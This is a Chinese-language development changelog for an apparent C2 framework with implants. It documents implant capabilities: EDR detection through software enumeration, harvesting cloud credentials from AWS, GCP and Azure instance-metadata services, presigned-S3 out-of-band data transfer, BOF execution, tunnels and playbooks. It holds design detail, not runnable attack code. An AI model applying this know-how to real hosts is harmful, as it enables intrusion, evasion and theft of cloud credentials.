  - 世界模型投影（`internal/worldmodel/capability_projection.go`）扫描前 32 个包的 name+publisher，命中 EDR 特征（Defender/CrowdStrike/Sysmon/osquery/Wazuh/SentinelOne/auditd 等）时登记 `SECURITY_CONTROL`（vendor=`installed_software`、state=`present`、`RUNS_ON` 主机）；报告 ATT&CK 新增 `T1518`（Software Discovery）映射。
  - 测试：`internal/capability/builtin_test.go`（别名/元数据/linter/参数）、`internal/task/caps_v3_governance_test.go`（低噪声人工任务直接 `QUEUED`）、`internal/worldmodel/capability_projection_test.go`（CrowdStrike 包投影 SECURITY_CONTROL/RUNS_ON）、`implant/workhorse/caps_software_test.go`（dpkg/apk 解析、去重排序截断、能力调用；Windows 主机断言至少返回 1 个注册表软件项）、Rust `tests.rs::software_enum_parsers_and_capability`（解析/终态化/参数校验/能力调用，Windows 同样断言非空）；Linux e2e `TestM10SoftwareEnumCapability`（非法 `max_items` 创建前拒绝；低噪声无需审批直接 COMMITTED；dpkg/apk 实际主机数据库来源与 bash 包断言）。
  - 边界：仅支持 Linux dpkg/apk 与 Windows Uninstall 注册表，不支持 rpm 数据库、MSI 产品缓存/UWP/应用商店应用或依赖关系分析；只读无 footprint；单结果超过服务端 16 KiB 内联阈值时会自动转存 Artifact（`task get` 显示 Artifact 提示，可用 `c2ctl artifact get <id> --out -` 获取）；`max_items` 默认 64 以尽量保持内联。
- **P1/M13 后渗透能力包 v3-2 第一批：云实例元数据采集（2027-01-01）**：
  - 新增内置能力 `linux.cloud_metadata`（总数 43；别名 `cloud_metadata`/`cloud-metadata`；`NoiseTier=3`、`AT_MOST_ONCE`、`AIAllowed=false`、`RequiresCleanState=true`、`EXCLUSIVE_MUTATE`、`OutputNormalizer=norm.linux.cloud_metadata.v1`、`TaintOutput=true`、EDRMatrix 含 `aws_guardduty`/`azure_defender`/`crowdstrike_falcon`、OS linux/windows、默认任务超时 20s）。参数 `provider`（`auto`/`aws`/`gcp`/`azure`，默认 `auto`）、`endpoint`（可选；仅接受 http/https 且主机为回环/链路本地/`localhost`/`metadata.google.internal`/`fd00:ec2::254`，禁止 userinfo/query/fragment/路径前缀，≤512 字符）、`timeout_ms`（50..10000，默认 2000，作为整体查询预算）；未知参数拒绝。
  - `internal/cloudmeta` 零依赖实现：禁用代理与重定向（3xx 拒绝）、单响应体 ≤64 KiB、整体超时；AWS IMDSv2 `PUT /latest/api/token`（`X-aws-ec2-metadata-token-ttl-seconds: 21600`）并使用 `X-aws-ec2-metadata-token`，非 200 回退 IMDSv1，读取 instance-id/availability-zone/IAM role 列表与 role 凭据（映射为 `access_key_id/secret_access_key/session_token/token_type/expiration/code`）；GCP `Metadata-Flavor: Google` 读取 instance id/zone/服务账号 email/默认 token（403/404 视为无凭据）；Azure `Metadata: true` 读取 compute `vmId/name/location/resourceGroupName/subscriptionId` 与 IMDS OAuth token（400/404 视为无托管身份）；`auto` 按 aws→gcp→azure 探测，首个成功即返回；结果 `google.protobuf.Struct` 包含 `supported/provider/endpoint/instance_id/credentials_present` 及 provider 专属字段和可选 `credentials` 对象。
  - Go Workhorse `implant/workhorse/caps_cloud.go` 与 Rust Workhorse `implant/workhorse-rs/src/capability/cloud_meta.rs` 双实现（非法参数→`INVALID_PARAMS`、超时→`TIMEOUT`、其余→`INTERNAL`）；Rust 侧通过 `Params::reject_unknown` 同步拒绝未知参数。世界模型投影仅在存在 `credentials` 时登记 `cloud_metadata:<provider>[:role][:service_account][:instance_id]` 的 `SECRET` clue（`SECRET_KIND_CLOUD_TOKEN`），不落原始凭据值；报告 ATT&CK 映射新增 `T1552.005`（Cloud Instance Metadata API）。
  - 测试：`internal/cloudmeta/cloudmeta_test.go`（endpoint/provider 校验、AWS IMDSv2/v1 回退与无角色、GCP、Azure 含无身份、auto 探测、拒绝重定向、外部 endpoint/超时护栏）；`internal/capability/builtin_test.go`（别名/元数据/linter/参数校验）；`internal/task/caps_v3_governance_test.go`（人工提交 PENDING_APPROVAL / AI 命中 `opsec.ai.not_allowed` 拒绝）；`internal/worldmodel/capability_projection_test.go`（SECRET clue 且原始凭据不出现在 observations）；`implant/workhorse/caps_cloud_test.go` 与 Rust `tests.rs::cloud_metadata_capability_aws_gcp_azure_and_guards`（本地 fake metadata HTTP server 覆盖三 provider/auto/重定向/参数拒绝）；Linux e2e `TestM10CloudMetadataCapability`（fake AWS metadata、HITL 审批后 COMMITTED，校验凭据不回显到 events）。
  - 边界：只读实例元数据查询，不修改元数据服务、不自动续期/使用云凭据；默认 endpoint `http://169.254.169.254`（GCP 同用 link-local IP + Header，不依赖 DNS 解析）；原始云凭据按既有 `cred_collect` 模式进入人工可见任务结果（高噪声需 HITL、AI 禁止、审计/outbox 不落原始值），尚未接入服务端凭据保险库/自动轮换；`endpoint` 仅限回环/链路本地受限主机。
- **P1/M13 第四批：Playbook 控制流增强（条件分支、延迟节点、成功/失败边与 completed 计数，2026-12-31）**：
  - 模型与契约（`internal/playbook/playbook.go`、`proto/cyberstrike/v1/control.proto` 纯增量）：`Node` 新增 `kind`（`""`/`"task"` 默认能力任务、`"condition"` 条件分支、`"delay"` 延迟门）、`condition`（确定性条件表达式）与 `delayMs`；`Edge` 新增 `when`（`""`/`"always"` 默认、`"success"`、`"failure"`、`"true"`、`"false"`）；`NodeResult` 新增 `kind`，`RunResult` 新增 `completed` 计数；proto 追加 `PlaybookNode.kind/condition/delay_ms`（8/9/10）、`PlaybookEdge.when`（3）、`PlaybookNodeResult.kind`（8）、`PlaybookRun.completed`（14），已 `buf generate`/`buf lint`/`buf breaking --against '.git#branch=main'` 通过。校验规则：condition 节点禁止 `capability_id`/`delay_ms`，表达式非空 ≤512 字符且必须通过语法与上游引用校验、至少一条 `true`/`false` 出边；delay 节点禁止 capability/condition/params，`delay_ms` 1..300000 且整条 Playbook 总延迟 ≤300000ms；task 节点禁止 condition/delay 字段；condition 源边只能是 `true`/`false`，task/delay 源边只能是 `always/success/failure`；同一节点禁止混合 labeled 与默认入边；kind/when 大小写与默认值做 canonicalization 并在持久化/重载时归一化。
  - 条件表达式（`internal/playbook/condition.go`）：确定性、无副作用的小语法——带引号字符串（含转义）、裸词字符串（如 `COMMITTED`、`submitted`）、数字（含负数/小数）、`true`/`false`/`null`、变量 `steps.NODE.state`/`steps.NODE.status`/`steps.NODE.task_id` 与 `params.NAME`、比较 `== != < <= > >=`、逻辑 `&& || !`（短路）、括号；数字按 float64 比较、字符串按字典序，数组/对象按 compact JSON 相等；无算术、无函数调用、无宿主访问；变量只能引用经 DAG 路径可达的上游节点（不可自引用/未来节点）；表达式长度 ≤512、嵌套 ≤32、token ≤256；运行时 `params` 经既有 `resolveNodeParams` 合并节点默认值与调用方字面量并支持严格 `{{params.X}}`/`{{steps.NODE.task_id|state}}` 模板（条件文本本身不做模板展开）；类型不符/缺失上游结果归为节点失败。
  - 执行语义（`Execute`）：无入边节点运行；仅有默认 `always` 入边的节点保持原 AND 依赖语义（任一上游失败/跳过则 skipped `upstream ...`，标记 `optional`/`continue_on_error` 则带 warning 继续）；含 labeled 入边的节点按 OR 触发（任一匹配即运行），条件未选中分支 skipped `no matching incoming branch condition`（不计失败、不触发 `stop_on_error`）；condition 节点本地求值返回 `status=completed`/`state=true|false`，delay 节点以 context 可取消定时器等待（取消/超时映射 failed），二者 `status=completed` 且不提交任务/不增加 submitted，只增加 `completed`；task 节点的 `success`/`failure` 边按提交错误、依赖等待后的终态（`COMMITTED`/`COMPLETED_AFTER_CANCEL` 成功；`FAILED`/`REJECTED_POLICY`/`REJECTED_HUMAN`/`CANCELLED_*`/`INVALIDATED_STALE`/`EXPIRED_TTL`/`UNCERTAIN_*`/`WAIT_TIMEOUT` 失败）或未等待时成功提交归类；运行 ledger 对 completed 节点写 `playbook.step.completed` 审计/outbox，run summary 与 run_json 带 completed/kind，其余 trace/幂等/策略/审批/租约边界不变（每个 task 节点仍经 `CreateTask`）。
  - 接口/UI/CLI：`internal/server/playbook_ops.go` 完整映射新 proto 字段（Get/List/Upsert/Run/ListRuns）；Web `GET /api/web/playbook` 直接返回含 `kind/condition/delayMs/when` 的内置/自定义定义、`POST /api/web/playbook` 返回含 `completed`/`kind` 的 run；Web VaultView Playbook 卡片展示「条件 …」「延迟 Nms」摘要并在执行 toast 显示控制节点完成数（已重建 `web/dist`）；`c2ctl playbook put --file` 支持 JSON 新字段，`get` 输出新字段，`run` 结果表新增 KIND 列（run RPC 超时提升到 6 分钟以覆盖最长 5 分钟延迟），`runs` 新增 COMPLETED 列；条件参数可用 `--param node.key=value` 或 `--params-json`，基于上游终态的分支请加 `--wait-dependencies`。
  - 验证：新增 `internal/playbook/condition_test.go`（27 条真/假表达式与 19 类语法/类型/引用/嵌套/长度错误）与 `internal/playbook/control_flow_test.go`（true/false 两分支、默认 params、裸词字符串、上游 `state/status/task_id`、依赖等待下 COMMITTED/FAILED 终态路由、failure 恢复边 + success join、delay 实测耗时/预取消/等待中取消、条件模板默认参数、22 项校验错误矩阵、SQLite 重载字段与 ledger/race）；新增 `internal/server/control_m10_flow_test.go`（proto 字段往返、非法控制流 InvalidArgument、full/quick 两分支运行、仅 2 个任务进入 task 账本、`playbook.step.completed/skipped` outbox、ListPlaybookRuns 持久化 completed/kind、缺必填参数拒绝、Web GET/POST 字段）；全量非 e2e `go test ./internal/... ./pkg/... ./cmd/... -count=1`、`go vet ./internal/... ./pkg/... ./cmd/...`、`buf` 校验、交叉构建、`cd web && npm run typecheck && npm run build` 通过；真实 Teamserver + `c2ctl` 实机闭环：`playbook put` 控制流定义 → `get` 显示 kind/condition/delayMs/when → `run --session sess-live` 走默认 true 分支输出 `completed=2 skipped=1` 与 `cond condition completed true` / `waitTrue delay completed` → `--param cond.mode=quick` 走 false 分支输出 `waitFalse delay completed` → `runs` 显示 COMPLETED=2 → `delete`。
  - 边界：本批只落地 condition/delay 节点与 success/failure/true/false 边；**审批节点、循环/重试、事件/定时触发器、Playbook 可视化编辑 UI 未实现**（后续批次）；条件表达式无算术/函数/属性链，`steps.NODE.state` 返回原始任务状态枚举字符串（如 `TASK_STATE_COMMITTED`），`status` 为 `submitted/completed/failed/skipped`，条件引用节点 ID 不能含 `.`；delay 同步阻塞调用（单节点 ≤5m 且整条 Playbook 总延迟 ≤5m，Web POST 会等待延迟结束）；`stop_on_error` 下普通节点失败会直接停止后续节点（失败分支处理节点需在 `continue_on_error` 策略或失败节点自身 `continue_on_error/optional` 才执行）；条件求值错误按 failed 处理并走默认边传播，未选中分支 skipped 不写 failed；暂不支持引用任务结果内容（exit_code/输出）；`completed` 随 run_json/summary 保存但未新增 `playbook_runs` 独立列；Web 仅展示控制节点摘要，无可视化 DAG/条件编辑器，自定义 Playbook 运行时参数仍需 CLI 或默认值。

- **P1/M13 第三批：Outbox 事件 Webhook 订阅（HMAC-SHA256 签名、重试/死信/重投，2026-12-31）**：
  - 契约与迁移：`proto/cyberstrike/v1/control.proto` 增量新增 `CreateWebhookSubscription`/`ListWebhookSubscriptions`/`DeleteWebhookSubscription`/`ListWebhookDeliveries`/`RedeliverWebhookDelivery`/`TestWebhookSubscription` 及消息（`WebhookSubscription{subscription_id,name,url,event_patterns,status,created_seq,created_at,updated_at,secret}`、`WebhookDelivery{delivery_id,subscription_id,event_seq,topic,state,attempts,next_attempt_at,last_status_code,last_error,payload_size,created_at,updated_at,delivered_at}`、`TestWebhookSubscriptionResponse{ok,status_code,error,duration_ms}` 等，`secret` 仅在创建响应返回一次）；已 `buf generate`/`buf lint`/`buf breaking` 通过。迁移 `internal/store/migrations/0027_event_webhook_subscriptions.sql` 新增 `webhook_subscriptions`、`webhook_deliveries`（`UNIQUE(subscription_id,event_seq)`、按到期时间/订阅/创建时间索引、保存 `payload_json` 快照）与单行 `webhook_worker_state`（持久化 outbox 扫描游标）。
  - 控制面与安全边界（`internal/server/control_webhooks.go`、`operators.go`、`web.go`）：创建校验名称 1..128、URL 仅 http/https 且无 userinfo/≤2048、事件模式 1..32 个（允许字母数字 `.`/`_`/`-`，`*` 仅可单独或尾部 `.*`，去重）；服务端生成 32 字节随机签名密钥（base64url），仅在创建响应返回；`created_seq` 取创建时 outbox 最大 seq（不投递订阅前历史事件）；删除订阅同步清理其投递记录；`ListWebhookSubscriptions` 永不返回密钥，`ListWebhookDeliveries` 仅返回元数据与 payload 字节数（不返回 payload 体）并支持 `subscription_id`/合法 `state` 过滤（默认 100、上限 500）；`RedeliverWebhookDelivery` 将记录重置为 `PENDING`/attempts=0/清空错误并重新进入重试预算；`TestWebhookSubscription` 同步发送一条带签名的 `webhook.test` 信封（不落投递台账，返回 `ok/status_code/error/duration_ms`）。Connect-JSON 已映射 6 个方法；RBAC：命名账户写操作（Create/Delete/Redeliver/Test）纳入 `operatorDeniedMethods` 仅 admin 可调用，`ListWebhookSubscriptions`/`ListWebhookDeliveries` 允许 operator 与 auditor 只读，MCP/AI/builder/analyzer 角色无权限；每次创建/删除/重投/测试与死信均由 `store.AppendAudit` 记审计（`webhook.subscription.create|delete|test`、`webhook.delivery.redeliver|dead`），不写 outbox 事件以避免投递回环。
  - 投递 worker（`internal/server/webhook_worker.go`，`App.Start` 启动并由 `Close` 等待 `webhookDone` 退出）：按持久化游标从 outbox 增量扫描（单批 20），跳过 `webhook.*` 主题避免回环，按 `*`/`prefix.*`/精确匹配为 ACTIVE 订阅快照生成 `PENDING` 投递（`INSERT OR IGNORE` 依赖唯一键幂等；超 1 MiB payload 快照为 `{"truncated":true}` 并记录 `original_bytes`/`payload_truncated`）；信封 JSON 含 `delivery_id/subscription_id/event_seq/topic/aggregate_type/aggregate_id/trace_id/occurred_at/payload`；HTTP POST 头 `X-CyberStrike-Signature: sha256=hex(HMAC-SHA256(secret, timestamp+"."+body))`、`X-CyberStrike-Timestamp`（Unix 秒）、`X-CyberStrike-Delivery`、`X-CyberStrike-Event`，`Content-Type: application/json`，`User-Agent: CyberStrike-Webhook/1`，5s 超时、禁止跟随重定向（返回 3xx 视为失败且不泄漏签名密钥）；状态机 `PENDING→DELIVERING→DELIVERED` 或失败 `RETRY` 指数退避（默认最大 5 次尝试，基础 2s 翻倍、封顶 5m）至 `DEAD`；重启时 `DELIVERING` 恢复为 `RETRY`；投递 payload 快照保证每次重试/人工重投请求体一致；`runWebhookWorkerWithConfig` 支持测试注入轮询/退避/尝试次数/超时参数。
  - CLI：`cmd/c2ctl/webhook.go` 新增 `c2ctl webhook create --name --url --pattern <可重复>`（打印订阅 ID/URL/模式与一次性 secret 及签名说明）、`list`、`delete <id>`、`deliveries [--subscription --state --limit --json]`、`redeliver <delivery_id>`、`test <subscription_id>`（非 2xx 返回错误）。
  - 验证：新增 `internal/server/webhooks_test.go`（CRUD 校验/secret 一次返回/列表脱敏/删除级联/审计，Web Connect JSON admin 成功与 operator 403，RBAC 矩阵；worker 匹配 `*`/`task.*`、跳过 `webhook.*`、订阅前历史事件不投递、HMAC 签名与信封/头校验；500×2→200 重试 3 次同快照成功；2 次失败死信与审计、状态过滤、重投成功、同步 test ping 成功/503 且信封/头部投递 ID 一致、删除清理；worker 重启持久化游标继续投递）；`internal/server/webhooks_test.go` `-race` 通过；全量非 e2e `go test ./internal/... ./pkg/... ./cmd/... -count=1`、`go vet ./internal/... ./pkg/... ./cmd/...`、`buf lint`/`buf breaking`、Linux/Windows amd64（workhorse 普通与 ghost、teamserver、c2ctl）交叉构建、`GOOS=linux go test -c ./tests/e2e`、`cd web && npm run typecheck` 通过；真实 Teamserver + 本地 HTTP 接收端 + `c2ctl` 实机闭环：`login` → `webhook create`（一次性 secret）→ `webhook list` → `webhook test`（200，接收端收到 `webhook.test`，HMAC 签名验签通过且头/信封投递 ID 一致）→ `webhook delete`。
  - 边界：订阅与投递台账为全局控制面对象，不按项目/VRF 分区（仅 admin 可创建/删除/重投/测试，operator/auditor 可读元数据但不得读取 payload 体）；签名密钥以明文列存于 SQLite（启用信封加密时随数据库静态加密），暂无密钥轮换/多密钥版本、订阅 update/pause、按 payload 条件过滤或每订阅独立重试/退避配置；不投递订阅创建前历史事件，首次启动游标从当前 outbox 尾部开始；worker 串行扫描与投递（无并发 fanout），禁止 HTTP 重定向并视 3xx 为失败；payload 超过 1 MiB 截断；死信/重试只写审计不写 outbox（防止 Webhook 回环）；无 Web UI 管理页与 OpenAPI 导出；未做真实外部接收端公网联调。

- **P1/M13 第二批：OOB 外部对象存储后端（S3 兼容分片直传 + 预签名 URL，2026-12-31）**：
  - `internal/oob/s3.go` 新增 `ChunkBackend` 接口与零依赖 S3 兼容后端（AWS SigV4，标准库 HMAC-SHA256，无新依赖）：`S3Options{Endpoint,Bucket,Region,AccessKey,SecretKey,SessionToken,Prefix,PathStyle,HTTPClient}`；严格校验 http/https endpoint（不允许 path/query/fragment）、bucket 名、prefix 字符、access/secret 必填；支持 path-style（`endpoint/bucket/key`，MinIO 推荐，默认）与 virtual-host（`bucket.endpoint/key`）；对象键 `<prefix><transferID>/chunk-<index>.bin`；`PresignPut` 生成带 `X-Amz-Algorithm/Credential/Date/Expires/SignedHeaders=host/Security-Token?/Signature` 的查询签名 PUT URL（`UNSIGNED-PAYLOAD`，TTL 1s..7d）；`Get`/`DeleteTransfer` 使用标准 Authorization 头签名请求（`SignedHeaders=host;x-amz-content-sha256;x-amz-date`，可选 `x-amz-security-token`）；GET 限量读取 ≤`MaxChunkLen`，404 视为对象不存在；DELETE 对 404/204/200 幂等，逐分片顺序删除（上限 16384，返回首个错误）；secret 仅驻留内存、不记录日志。
  - `internal/oob/oob.go` Hub 扩展：新增 `NewHubWithBackend`/`OpenHubWithBackend`（`OpenHub`/本地持久化默认行为不变）；Offer 元数据仍保存在 `<data-dir>/oob/<transfer>/meta.json`（仅 token SHA-256 哈希与 chunk 数/TTL，重启可恢复），密文分片写入/读取外部后端；`PUT /oob/<transfer>/<index>` 在载体校验 bearer token/过期/索引后（不读取请求体）返回 `307 Temporary Redirect` + `Location: <presigned PUT URL>` + `X-CS-OOB-Direct: <backend>`，由 Workhorse 直接向对象存储发送密文；`GET` 仍经 Hub bearer 鉴权并由服务端签名拉取；`DELETE`/过期清理/`FetchChunks` 后删除均同步清理本地元数据与远端对象（best-effort）；`UsageStats` 增加 `remote`/`backend` 字段并出现在 `/api/web/data-plane`；活动 offer 数/TTL 本地强制，Offer 阶段按 `chunkCount*MaxChunkLen <= MaxTotalBytes` 校验单 offer 上界，拉取时再次限制单分片 ≤`MaxChunkLen`；零知识边界保持：Workhorse 使用仅存在于控制通道的 transfer key 做 XChaCha20-Poly1305 分片密封，Hub/S3 只见密文。
  - Workhorse 重定向安全加固（`implant/workhorse/blobout.go`）：OOB 上传使用克隆的 `http.Client` 与自定义 `CheckRedirect`，最多跟随 5 次 HTTP(S) 重定向，并在任何重定向请求上剥离 `Authorization`（Hub bearer token）与 `Cookie`，只使用预签名 URL 自身的查询签名，确保跨主机/端口上传到 S3 时不泄漏 Hub 令牌；307 保留 PUT 方法与密封分片请求体；既有上传失败回退带内 Blob 分片路径不变。
  - Teamserver 配置与接线：`Config` 与 `cmd/teamserver` 新增 `--oob-s3-endpoint`、`--oob-s3-bucket`、`--oob-s3-region`（默认 us-east-1）、`--oob-s3-access-key`、`--oob-s3-secret-key`、`--oob-s3-session-token`、`--oob-s3-prefix`、`--oob-s3-path-style`（默认 true）；access/secret/session token 支持环境变量回退 `CYBERSTRIKE_OOB_S3_ACCESS_KEY`/`CYBERSTRIKE_OOB_S3_SECRET_KEY`/`CYBERSTRIKE_OOB_S3_SESSION_TOKEN`；仅当 `--oob-s3-endpoint` 非空时启用 S3 后端（`OpenHubWithBackend`），否则保持本地持久化 Hub；若配置了其他 `--oob-s3*` 选项却缺少 endpoint 或后端配置非法则启动 fail-closed 报错；启动日志记录 `oob_backend=local|s3`（不记录密钥）；无 proto/迁移改动。
  - 验证：新增 `internal/oob/s3_test.go`（假 S3 服务验证 307 直传保留方法/请求体、预签名查询与签名 Authorization 头、错误 token 在重定向之前 403、Hub GET 代理与 `FetchChunks` 拉取、XChaCha20 解密一致、Offer 元数据重启重载后仍可从 S3 拉取、删除与过期清理移除远端对象、`UsageStats` remote/backend、path-style/virtual-host 地址与非法配置矩阵）；`internal/server/oobs3_wiring_test.go`（`Start` 带假 S3 启用 s3 后端、`/api/web/data-plane` 可用 Usage 字段、缺失 endpoint/非法 endpoint 启动失败）；`implant/workhorse/blobout_redirect_test.go`（模拟 Hub 307 → 存储服务，验证 Workhorse 跟随重定向保留 PUT 体、不转发 `Authorization`、密文可用 transfer key 解密）；`go test ./internal/... ./pkg/... ./cmd/... -count=1`、`go vet`、Linux/Windows amd64/ghost/arm64 交叉构建与 `GOOS=linux go test -c ./tests/e2e` 通过。
  - 边界：S3 后端为单桶原型：仅 AWS SigV4 + PUT/GET/DELETE 单对象 API，无分片上传（multipart）、无批量 DeleteObjects（逐分片顺序删除，超大传输清理较慢）、无桶生命周期/CORS 自动配置、无 SSE/KMS 头、无重试/退避（失败沿用 Workhorse OOB 失败回退带内分片）；S3 模式下 `used_bytes` 本地不统计直传字节（活动 offer 数/TTL/单 offer 上界仍强制）；`GET /oob` 由 Hub 在持锁状态下同步拉取远端对象；预签名 PUT 未签名 Content-Length/校验和（拉取时校验单分片上限，Workhorse 始终发送 ≤`MaxChunkLen` 密文）；未在真实 MinIO/AWS S3/OSS 环境实跑（仅假 S3 集成测试）；使用 Workhorse 共享 `http.Client` Transport，若构建配置 TLS 指纹设置了覆盖 `server_name` 且 S3 endpoint 为不同 HTTPS 主机，重定向到 S3 时 SNI 可能不匹配；`--oob-s3-secret-key` 仅建议通过环境变量提供。
- **P1/M13 第一批：字节码 VM 执行轨道（三轨执行完整化第一步，2026-12-31）**：
  - `internal/bytecode` 纯数据字节码与受限 DSL 编译器：定义紧凑 `CSVM v1` 二进制格式（magic/version/flags/max_steps/max_stack/locals/常量池/指令流；常量支持 null/bool/float64/string；指令集含常量/参数/字段/下标/局部/算术/比较/逻辑/跳转/数组/对象/`len`/返回，共 29 个 opcode），硬上限 code 64 KiB、module 128 KiB、常量 1024、局部 64、栈 256、`max_steps` 默认 200000/硬上限 1,000,000、字符串 64 KiB、数组 4096、对象键 1024、输出 1 MiB；`Encode/Decode/Validate` 校验指令边界、常量/局部下标与跳转目标，`Disassemble` 输出可读列表；编译结果确定性（同源同 SHA-256）。受限类 C DSL 语法：`function main(params) { ... }`、`let`、局部赋值、`i++/--`、`if/else`、`while`、`for`、`return`、`|| && == != < <= > >= + - * / % ! -`、成员/下标访问、数组/对象字面量、`len(expr)` 内建；无函数定义/调用（除 `len`）、无宿主/IO/syscall/文件/网络/并发原语，仅局部变量可赋值；静态分析输出 `params_used`（`params.x` 访问集合）；`Lint` 报告错误与告警（无 return、静态恒真/空条件循环依赖步数限制、大字符串常量、未使用局部变量等），源码 ≤64 KiB。
  - `internal/bytecode/vm.go` 纯 Go 只读解释器（Workhorse 内置共享同一实现，零新增可执行/RX 页）：严格类型与边界检查（除零/取模零、非数值运算、越界下标、非对象字段访问、重复对象键、非有限数等均返回结构化错误），每 256 条指令检查 `context` 取消/超时，步数上限取 `min(header.max_steps, task.max_steps, 1,000,000)`；结果值校验为 JSON-safe 且 ≤1 MiB；`ErrStepLimit`/`ErrStack`/`ErrType`/`ErrRuntime` 具名错误。
  - 新能力 `linux.bytecode`（`ExecUnit=EXEC_UNIT_BYTECODE_VM`，总数 42；`NoiseTier=1`、`AT_LEAST_ONCE`、`SHARED_READ`、`AIAllowed=true`、`TaintOutput=true`、`OutputNormalizer=norm.linux.bytecode.v1`、OS `linux/windows`、arch `amd64`、默认超时 15s，别名 `bytecode`）：参数 `path` 或 `bytecode_base64` 二选一（模块 ≤128 KiB）、可选 `params` 对象（≤256 KiB）与 `max_steps`（1..1,000,000）；`internal/capability/builtin.go` 同步 schema 与校验；Workhorse `implant/workhorse/vm.go` 解码模块并执行，结果以 `google.protobuf.Struct` 返回 `{supported,exec_unit:"bytecode_vm",vm_version,value,steps,max_steps,module_bytes,duration_ms}`，非法模块/参数映射 `INVALID_PARAMS`，超时/取消映射 `TIMEOUT`/`CANCELLED`；结果按既有 `task.result.linux.bytecode` 通用结构化 observation 归一化（报告 ATT&CK 映射补 `T1059`）。
  - 工具面：`c2ctl bytecode lint --file <src> [--json]`、`compile --file <src> [--out module.csb] [--max-steps N] [--json|--base64]`（写文件 0600；`-` 支持 stdin/stdout）、`disasm --file module.csb`；新增 operator Web API `POST /api/web/bytecode/lint` 与 `POST /api/web/bytecode/compile`（严格 JSON 拒绝未知字段、`source` ≤64 KiB、`max_steps` ≤1,000,000；鉴权走 `authorizeOperatorAPI`，返回 `LintResult`/`{bytecode_base64,bytecode_size,info,warnings,disassembly?}`；编译错误 400）。
  - 验证：新增 `internal/bytecode` 编译/编码/反汇编/运行/限制/取消/校验/篡改/诊断测试、`internal/capability/bytecode_test.go`、`implant/workhorse/vm_test.go`（inline/path/空参/错误/步数限制/超大文件）、`internal/server/webbytecode_test.go`；全量非 e2e 单测、`go vet`、Linux/Windows amd64/ghost/arm64 交叉构建与 `GOOS=linux go test -c ./tests/e2e` 通过；真实 Teamserver + Workhorse 实机闭环：`c2ctl bytecode compile` 生成 175B 模块 → 会话上线 → `c2ctl run <session> linux.bytecode --params-json ... --wait` 返回 `TASK_STATE_COMMITTED`，结构化 `value={sum:4,host:"live-box",tag:"vm-live"}`、`steps=114`、`max_steps=5000`、`module_bytes=175`。
  - 边界：DSL 为受限类 C 子集，不支持自定义函数/调用（除 `len`）、`break/continue`、位运算、嵌套块级作用域（局部变量函数级扁平）、格式化输出/异常捕获；VM 为纯数据计算轨道，不提供目标读写/syscall/网络/进程能力（此类仍由受治理的原生能力承担），暂未接 `StructuredEmit` 专用投影或世界模型实体投影（仅通用结果 observation）；编译/lint 无服务端持久化与 Web 编辑器界面，编译产物通过 CLI/HTTP 返回后由操作员以 base64/文件参数交给任务；模块仓库 `bytecode` kind 后续已由隐蔽基线第五批 `DispatchModulePackage` 接入 `linux.bytecode` 受治理派发（仍可走 `linux.bytecode` 参数路径）；Linux 真实运行未验证（本机 Windows 实机验证）。
- **P0/M12 第五批（P0 收尾）：长任务 Job 管理、BOF 崩溃隔离、Payload Store 版本/diff、动态补全与时间线（2026-12-31）**：
  - 长任务 Job 管理：在 Teamserver 控制面实现 `jobManager`（`internal/server/jobs.go`），为存活超过单次 RPC 的会话级流式操作提供稳定 `job_id`、状态机（`RUNNING`/`CANCELLING`/`COMPLETED`/`CANCELLED`/`FAILED`）、每会话 32 个活动作业上限、最近 128 条结束历史、输入/输出字节计数与可取消函数。首批接入 PTY 终端（`ptySession` 的 `jobID`，取消时 `Finalize("operator_cancel", true)`，输入/输出按字节计入）与端口转发 Tunnel（forward/reverse 派生可取消上下文，取消即结束流；包含反向隧道接收/发送字节）。每次 open/close/cancel 写入 outbox（`job.opened`/`job.closed`/`job.canceled`）与 `audit_ledger`（`job.open`/`job.close`/`job.cancel`）；新增 operator-only RPC `ListJobs`（按会话/类型/是否含历史/limit 过滤，受项目范围与 `auditor` 只读约束）与 `CancelJob`（仅活动且可取消作业，项目/会话范围校验）；Connect-JSON 映射；`c2ctl jobs list/kill`；Web 会话工作台新增「作业」子页签（`JobsTab.tsx`，2.5s 轮询 `ListJobs`、显示类型/状态/目标/流量/摘要并提供取消按钮，`WorkspaceTab` 与 hash 路由增加 `jobs`）。任务执行仍归持久化任务台账、Blob 传输仍归 `blobxfer`，不重复建账。
  - BOF 崩溃隔离原型：`implant/workhorse/bof_isolated.go` 将 `linux.bof` 的每次执行放入当前 Workhorse 二进制的短生命周期子进程（环境变量 `CS_WORKHORSE_BOF_HELPER=1` 在 `main()`/测试 `TestMain` 加载配置前进入 helper 模式）：COFF/base64/入口/参数通过 stdin JSON 传入，结果（返回值/Beacon 输出）经 stdout JSON 返回；父进程对 stdout/stderr 使用有界缓冲，默认 30s 超时（能力参数新增可选 `timeout_ms`，1..600000，默认 30000；`internal/capability/builtin.go` 同步 schema 与校验），超时杀死子进程并映射 `TIMEOUT`，子进程异常退出（空指针/非法指令/访问违例等）映射为 `errBOFCrash` 结构化错误并保留退出码，父进程继续正常轮询。Windows 实机用 mingw 编译真实 COFF fixture 验证正常调用、空指针崩溃后父进程存活并可继续执行下一个 BOF、死循环 400ms 超时杀死、超限 `timeout_ms` 拒绝。
  - Payload Store 版本/血缘与结构 diff：迁移 `0026_p0_payload_store_lineage.sql` 给 `payloads` 增加 `version`/`parent_payload_id`/`origin`/`size_bytes` 及 `(listener_id, name, created_at DESC)` 索引；`RecordPayloadRequest` 增量 `origin`/`size_bytes`，`PayloadRecord` 增量 `version`/`parent_payload_id`/`origin`/`size_bytes`（proto 纯增量，已 `buf generate`/`buf lint`/`buf breaking` 通过）；服务端在同一 `(listener_id, name)` 系列内自动递增版本并串联 parent（不同名/监听器从 v1 起），`c2ctl build` 写入 `origin=cli-build` 与二进制大小，Web 构建写入 `origin=web-build` 与大小；新增只读 RPC `DiffPayloads`（增量化 `PayloadChange`/`DiffPayloadsResponse`，输出 `sha256_changed`/`size_delta`/`identical` 以及 metadata 与 `build_spec_json` 扁平化路径差异）；CLI `payloads` 列表增加 VERSION/PARENT/ORIGIN/SIZE/LISTENER 列，新增 `c2ctl payloads show <id> [--json]` 与 `c2ctl payloads diff <from> <to> [--json]`。
